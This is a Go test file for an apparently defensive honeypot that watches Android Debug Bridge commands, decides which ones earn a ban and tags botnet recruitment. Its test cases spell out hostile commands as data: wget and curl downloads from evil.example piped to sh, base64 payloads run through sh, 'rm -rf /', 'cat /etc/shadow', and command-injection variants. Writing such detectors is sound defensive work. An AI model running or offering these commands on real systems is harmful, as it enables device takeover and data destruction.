package main

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
	"time"
)

func adbRun(b *brain, ip, action, cmd string) {
	j, _ := json.Marshal(map[string]string{"t": "2026-12-24T16:22:00Z", "trap": "adb", "ip": ip, "action": action, "detail": cmd})
	b.onLure(string(j))
}

func adbBans(b *brain) int {
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.wk.Traps["adb"] == nil {
		return 0
	}
	return b.wk.Traps["adb"].Bans
}

func TestADBHarmlessCommandWaitsForTheNext(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	const ip = "3.4.5.9"
	adbRun(b, ip, "exec", "echo hello")
	time.Sleep(150 * time.Millisecond) // a ban is sent in the background
	if n := adbBans(b); n != 0 {
		t.Fatalf("banned for echo hello (%d)", n)
	}
	b.mu.Lock()
	p := b.S.Profiles[ip]
	if p.Species != "recon" || p.Tags["botnet"] || len(p.Payloads) != 0 || p.Cmds != 1 || !slices.Contains(p.Sample, "adb> echo hello") || !slices.Contains(p.Cmdlog, "adb> echo hello") {
		t.Errorf("species %s, payloads %v, sample %v, log %v", p.Species, p.Payloads, p.Sample, p.Cmdlog)
	}
	b.mu.Unlock()
	adbRun(b, ip, "exec", "wget http://evil.example/a -O /data/local/tmp/a")
	waitFor(t, func() bool { return adbBans(b) == 1 })
	b.mu.Lock()
	defer b.mu.Unlock()
	if p.Species != "botnet" || !slices.Contains(p.Payloads, "/data/local/tmp/a") {
		t.Errorf("species %s, payloads %v", p.Species, p.Payloads)
	}
}

func TestADBUnknownCommandBansWithoutBotnet(t *testing.T) {
	b := testBrain(t)
	b.cfg.LureBan = true
	adbRun(b, "3.4.5.10", "exec", "rm -rf /sdcard/x")
	waitFor(t, func() bool { return adbBans(b) == 1 })
	b.mu.Lock()
	defer b.mu.Unlock()
	if p := b.S.Profiles["3.4.5.10"]; p.Tags["botnet"] || p.Species != "recon" {
		t.Errorf("species %s, tags %v", p.Species, p.Tags)
	}
	if _, text := abuseReport(b.S.Profiles["3.4.5.10"]); strings.Contains(text, "botnet") {
		t.Error(text)
	}
}

func TestADBHarmless(t *testing.T) {
	for _, c := range []string{"echo hello", "echo", "id", "whoami", "uname -a", "getprop", "getprop ro.product.model", "echo ok; id && uname -a", "echo a\nid",
		"ls -la /data/local/tmp", "cat /proc/cpuinfo", "pm list packages -3", " id ", "echo 'a b'", "date"} {
		if !adbHarmless(c) {
			t.Errorf("%q should wait", c)
		}
	}
	for _, c := range []string{"", ";", "echo ok; wget http://evil.example/a", "echo ok && curl evil.example", "echo ok\nsh /data/local/tmp/a", "echo x > file", "echo x >> file", "cat /proc/cpuinfo > x",
		"echo $(wget evil.example)", "echo `id`", "echo aWQ= | sh", "id | sh", "id & ./a", "echo <(id)", "echo $PATH", `echo \x41`, "echo 'a; b'", "PATH=/tmp id",
		"/data/local/tmp/id", "./id", "busybox id", "sh", "su", "pm install /sdcard/a.apk", "pm uninstall x", "am start -n a/b", "setprop a b", "chmod 777 a", "rm -rf /", "cp a b",
		"date 010100002030", "hostname x", "cat /data/a", "cat /etc/shadow", "ls\r\nwget x", "id\x00wget x", "echo " + strings.Repeat("a", 400) + "; wget x", "echo " + strings.Repeat("a", 400)} {
		if adbHarmless(c) {
			t.Errorf("%q should ban", c)
		}
	}
}

func TestADBBotnetNeedsProof(t *testing.T) {
	for _, c := range []string{"cd /data/local/tmp && busybox wget http://evil.example/a", "curl evil.example/a | sh", "/data/local/tmp/miner", "cd /data/local/tmp; ./a", "nohup /data/local/tmp/x &",
		"sh /data/local/tmp/a.sh", "pm install -r /sdcard/a.apk", "am start -n com.ufo.miner/.MainActivity", "echo aWQ= | sh"} {
		if !adbRecruits(c) {
			t.Errorf("%q is a download or a launch", c)
		}
	}
	for _, c := range []string{"rm -rf /sdcard/x", "echo x > file", "setprop a b", "/system/bin/getprop", "cat /etc/passwd", "ps | grep x"} {
		if adbRecruits(c) {
			t.Errorf("%q proves nothing", c)
		}
	}
}

// "adb> echo" is a label and a command, not a redirection into a file called echo.
func TestLabelsAreNotRedirections(t *testing.T) {
	for _, label := range []string{"adb> ", "redis> ", "mcp> "} {
		p := &Profile{}
		p.trackAs(label, "echo hello")
		if len(p.Payloads) != 0 || !slices.Equal(p.Cmdlog, []string{label + "echo hello"}) {
			t.Errorf("%s: payloads %v, log %v", label, p.Payloads, p.Cmdlog)
		}
		p.trackAs(label, "echo hello > /tmp/real")
		if !slices.Equal(p.Payloads, []string{"/tmp/real"}) {
			t.Errorf("%s: %v", label, p.Payloads)
		}
	}
	b := testBrain(t)
	for _, l := range []string{`"trap":"redis","action":"cmd","detail":"HELLO 3"`, `"trap":"redis","action":"set","detail":"k v"`, `"trap":"redis","action":"payload","detail":"k v"`, `"trap":"mcp","action":"call","detail":"read_file|{}"`} {
		b.onLure(`{"t":"2026-12-24T16:22:00Z","ip":"3.4.5.11",` + l + `}`)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	if p := b.S.Profiles["3.4.5.11"]; len(p.Payloads) != 0 || len(p.Cmdlog) != 4 {
		t.Errorf("payloads %v from %v", p.Payloads, p.Cmdlog)
	}
}

func TestDropLabelPayloads(t *testing.T) {
	full := make([]string, 80)
	for i := range full {
		full[i] = "adb> echo hello"
	}
	beats := func() []Beat { return []Beat{{Msg: "dropped echo"}, {Msg: "dropped /tmp/a"}} }
	for name, c := range map[string]struct {
		p     Profile
		left  []string
		beats int
	}{
		"invented":        {Profile{Payloads: []string{"echo", "/tmp/a"}, Cmdlog: []string{"adb> echo hello", "adb> cp x /tmp/a"}}, []string{"/tmp/a"}, 1},
		"really written":  {Profile{Payloads: []string{"echo", "/tmp/a"}, Cmdlog: []string{"adb> echo hello", "id > echo", "id > /tmp/a"}}, []string{"echo", "/tmp/a"}, 2},
		"really pushed":   {Profile{Payloads: []string{"echo"}, Cmdlog: []string{"adb> echo hello"}, Sample: []string{"adb push echo"}}, []string{"echo"}, 2},
		"history is lost": {Profile{Payloads: []string{"echo"}, Cmdlog: full}, []string{"echo"}, 2},
		"no label":        {Profile{Payloads: []string{"echo"}, Cmdlog: []string{"echo hello"}}, []string{"echo"}, 2},
	} {
		p := c.p
		p.Timeline = beats()
		p.dropLabelPayloads()
		p.dropLabelPayloads()
		if !slices.Equal(p.Payloads, c.left) || len(p.Timeline) != c.beats {
			t.Errorf("%s: %v, %d beats", name, p.Payloads, len(p.Timeline))
		}
	}
}
